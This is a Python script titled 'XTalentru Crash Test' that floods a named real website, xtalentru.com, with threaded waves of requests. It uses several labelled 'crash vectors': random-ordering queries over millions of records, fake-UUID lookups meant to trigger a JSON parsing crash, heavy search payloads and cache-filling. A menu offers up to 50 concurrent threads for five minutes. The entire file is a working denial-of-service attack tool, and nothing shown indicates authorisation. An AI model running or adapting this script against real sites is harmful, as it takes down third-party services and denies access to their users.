#!/usr/bin/env python3
import requests
import threading
import time
import uuid
import random

BASE_URL = "https://xtalentru.com"

def crash_random_ordering():
    """Trigger Random() ordering on 2.4M records - MAIN CRASH VECTOR"""
    try:
        response = requests.get(f"{BASE_URL}/api/list_resume", timeout=30)
        print(f"Random crash: {response.status_code} - {len(response.content)} bytes")
    except Exception as e:
        print(f"Random crash failed: {e}")

def crash_json_parse():
    """Trigger json.loads(None) crash"""
    try:
        fake_uuid = str(uuid.uuid4())
        response = requests.get(f"{BASE_URL}/api/recruite/profile_document/{fake_uuid}", timeout=10)
        print(f"JSON crash: {response.status_code}")
    except Exception as e:
        print(f"JSON crash failed: {e}")

def crash_complex_search():
    """Complex search to overload system"""
    try:
        payload = {
            "query": "python java react node angular vue docker kubernetes aws azure",
            "zipcode": random.choice(["10001", "90210", "60601", "77001", "85001"]),
            "city": random.choice(["New York", "Los Angeles", "Chicago", "Houston"]),
            "metroCity": "New York,Los Angeles,Chicago,Houston,Phoenix,Philadelphia,San Antonio,San Diego,Dallas,San Jose",
            "days": "30",
            "work_auth": "US Citizen,Green Card,H1B,OPT,EAD",
            "relocation": "Yes",
            "travel": "50%"
        }
        response = requests.post(f"{BASE_URL}/api/list_resume", json=payload, timeout=30)
        print(f"Search crash: {response.status_code}")
    except Exception as e:
        print(f"Search crash failed: {e}")

def spam_cache():
    """Fill cache with unlimited timeout"""
    try:
        for _ in range(3):
            fake_uuid = str(uuid.uuid4())
            requests.get(f"{BASE_URL}/api/recruite/profile_document/{fake_uuid}", timeout=5)
        print("Cache spam completed")
    except Exception as e:
        print(f"Cache spam failed: {e}")

def run_crash_test(duration_minutes=2, threads=20):
    """Run crash test for specified duration"""
    print(f"Starting crash test with {threads} threads for {duration_minutes} minutes...")
    print("Target: https://xtalentru.com")
    
    end_time = time.time() + (duration_minutes * 60)
    
    while time.time() < end_time:
        thread_list = []
        
        # Create threads for different attack vectors
        for i in range(threads):
            if i % 4 == 0:
                t = threading.Thread(target=crash_random_ordering)
            elif i % 4 == 1:
                t = threading.Thread(target=crash_json_parse)
            elif i % 4 == 2:
                t = threading.Thread(target=crash_complex_search)
            else:
                t = threading.Thread(target=spam_cache)
            
            thread_list.append(t)
            t.start()
        
        # Wait for threads to complete
        for t in thread_list:
            t.join()
        
        print(f"Wave completed. Time remaining: {int(end_time - time.time())} seconds")
        time.sleep(0.5)  # Brief pause between waves

def quick_crash():
    """Quick crash test - spam Random() ordering"""
    print("Quick crash test - spamming Random() ordering...")
    
    threads = []
    for i in range(50):  # 50 concurrent requests
        t = threading.Thread(target=crash_random_ordering)
        threads.append(t)
        t.start()
    
    for t in threads:
        t.join()
    
    print("Quick crash completed")

if __name__ == "__main__":
    print("XTalentru Crash Test")
    print("1. Quick crash (50 concurrent Random() requests)")
    print("2. Full crash test (2 minutes, 20 threads)")
    print("3. Extreme crash test (5 minutes, 50 threads)")
    
    choice = input("Choose option (1-3): ").strip()
    
    if choice == "1":
        quick_crash()
    elif choice == "2":
        run_crash_test(duration_minutes=2, threads=20)
    elif choice == "3":
        run_crash_test(duration_minutes=5, threads=50)
    else:
        print("Invalid choice. Running quick crash...")
        quick_crash()